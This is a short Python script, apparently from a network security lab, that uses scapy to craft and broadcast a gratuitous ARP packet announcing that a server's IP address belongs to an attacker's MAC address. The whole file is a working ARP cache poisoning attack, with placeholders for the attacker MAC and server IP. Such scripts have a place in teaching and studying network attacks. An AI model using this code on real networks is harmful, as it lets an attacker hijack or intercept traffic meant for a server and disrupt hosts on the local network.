#!/usr/bin/python3
from scapy.all import *

E = Ether(dst = 'ff:ff:ff:ff:ff:ff', src = '<Attacker_MAC>')
A = ARP(hwsrc = '<Attacker_MAC>', psrc = '<Server_IP>', hwdst = 'ff:ff:ff:ff:ff:ff', pdst = '<Server_IP>')

pkt = E/A
pkt.show()
sendp(pkt)